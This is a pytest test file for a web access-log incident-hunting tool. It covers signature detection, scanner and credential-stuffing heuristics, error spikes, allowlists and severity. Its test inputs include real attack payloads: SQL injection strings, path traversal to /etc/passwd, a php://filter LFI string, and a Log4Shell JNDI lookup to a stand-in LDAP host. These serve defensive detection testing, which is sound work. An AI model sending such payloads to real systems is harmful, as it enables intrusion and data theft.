from accesshunt.behaviour import credential_stuffing, error_spikes, scanners
from accesshunt.incidents import Allowlist, hunt
from accesshunt.parser import parse_line, parse_lines
from accesshunt.signatures import match


def ids(mkline, **kw):
    return {h.signature.id for h in match(parse_line(mkline(**kw)))}


def test_sqli_variants(mkline):
    assert "SQ001" in ids(mkline, target="/p?id=1%20UNION/**/ALL/**/SELECT%201,2")
    assert "SQ002" in ids(mkline, target="/p?id=1%27%20or%20%271%27=%271")
    assert "SQ003" in ids(mkline, target="/p?id=1%20and%20sleep(5)")


def test_traversal_and_lfi(mkline):
    assert "PT001" in ids(mkline, target="/dl?f=..%2f..%2f..%2fetc%2fpasswd")
    assert "PT002" in ids(mkline, target="/dl?f=%252e%252e%252fetc%252fpasswd")
    assert "PT003" in ids(mkline, target="/view?page=php://filter/resource=index")


def test_log4shell_in_user_agent_and_scanner_ua(mkline):
    assert "CI003" in ids(mkline, ua="${jndi:ldap://x/a}")
    assert "UA001" in ids(mkline, ua="Mozilla/5.0 (compatible; Nuclei)")


def test_benign_requests_do_not_match(mkline):
    benign = ["/", "/products/42", "/search?q=union+station+tickets", "/blog/select-the-right-size",
              "/static/app.js?v=3", "/search?q=sleep+mask", "/docs/getting-started"]
    for target in benign:
        assert ids(mkline, target=target) == set(), target


def test_scanner_needs_breadth_and_errors(mkline):
    probe = [parse_line(mkline(ip="1.1.1.1", target=f"/p{i}", status=404, at=i)) for i in range(40)]
    busy_user = [parse_line(mkline(ip="2.2.2.2", target="/products", status=200, at=i)) for i in range(80)]
    found = scanners(probe + busy_user)
    assert [f.key for f in found] == ["1.1.1.1"]
    assert found[0].count == 40


def test_single_ip_stuffing_reports_accepted_logins(mkline):
    es = [parse_line(mkline(ip="9.9.9.9", method="POST", target="/login",
                            status=302 if i == 10 else 401, at=i * 2)) for i in range(30)]
    (f,) = credential_stuffing(es)
    assert f.key == "9.9.9.9" and f.count == 30 and f.successful == 1
    assert f.evidence[0].status == 302


def test_distributed_stuffing_and_normal_logins_ignored(mkline):
    botnet = [parse_line(mkline(ip=f"5.5.5.{i % 20}", method="POST", target="/api/v1/login",
                                status=401, at=i)) for i in range(60)]
    normal = [parse_line(mkline(ip=f"10.0.0.{i}", method="POST", target="/login", status=302, at=i * 30))
              for i in range(50)]
    found = credential_stuffing(botnet + normal)
    assert [f.key for f in found] == ["distributed"]
    assert found[0].count == 60
    assert credential_stuffing(normal) == []


def test_error_spike_against_baseline(mkline):
    base = [parse_line(mkline(status=500 if i % 60 == 0 else 200, at=i)) for i in range(0, 3600, 10)]
    spike = [parse_line(mkline(ip=f"10.1.0.{i}", status=503, at=4000 + i)) for i in range(30)]
    found = error_spikes(base + spike)
    assert len(found) == 1 and found[0].count == 30
    assert error_spikes(base) == []


def test_successful_attack_is_critical_blocked_is_high(mkline):
    ok = parse_line(mkline(ip="3.3.3.3", target="/p?id=-1%20union%20select%20pw%20from%20users", status=200))
    blocked = parse_line(mkline(ip="4.4.4.4", target="/p?id=-1%20union%20select%20pw", status=403))
    sev = {i.key: i.severity for i in hunt([ok, blocked])}
    assert sev == {"3.3.3.3": "critical", "4.4.4.4": "high"}


def test_allowlist_cidr_and_bad_values(mkline):
    allow = Allowlist(["# comment", "10.0.0.0/24", ""])
    assert "10.0.0.7" in allow and "10.0.1.7" not in allow and "not-an-ip" not in allow
    es = [parse_line(mkline(ip="10.0.0.5", target="/server-status"))]
    assert hunt(es) and hunt(es, allow) == []


def test_example_log_end_to_end(example_log):
    from accesshunt.incidents import Allowlist
    entries = list(parse_lines(example_log.read_text().splitlines()))
    allow = Allowlist((example_log.parent / "allowlist.txt").read_text().splitlines())
    got = {(i.category, i.key): i for i in hunt(entries, allow)}
    assert got[("sqli", "198.51.100.23")].severity == "critical"
    assert got[("credential_stuffing", "198.51.100.99")].successful == 2
    assert got[("credential_stuffing", "distributed")].requests == 75
    assert got[("scanner", "203.0.113.50")].requests == 44
    assert ("error_spike", "site") in got
    assert not any(k[1] == "10.0.0.5" for k in got)
